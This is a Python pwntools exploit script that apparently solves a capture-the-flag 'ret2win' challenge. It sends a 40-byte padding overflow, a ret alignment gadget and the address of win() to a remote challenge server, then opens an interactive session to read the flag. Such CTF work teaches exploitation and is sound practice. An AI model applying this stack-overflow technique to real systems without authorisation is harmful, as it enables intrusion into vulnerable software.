#!/usr/bin/env python3
from pwn import *

HOST = "warmup-baby-ret2win.challenges.bsides.shellmates.club"
PORT = 12004

elf = ELF("./dist/chall", checksec=False)
context.binary = elf

# Connect to remote server
io = remote(HOST, PORT)

# Offset: 32 bytes buffer + 8 bytes saved RBP
offset = 40

# Resolve win() address
win = elf.symbols["win"]

# Stack alignment gadget
rop = ROP(elf)
ret = rop.find_gadget(["ret"]).address

log.info(f"win() address: {hex(win)}")
log.info(f"ret gadget:    {hex(ret)}")
log.info(f"Offset:        {offset}")

# Construct payload
payload = flat(
    b"A" * offset,
    ret,
    win
)

io.sendlineafter(b"Name: ", payload)

# Receive flag
io.interactive()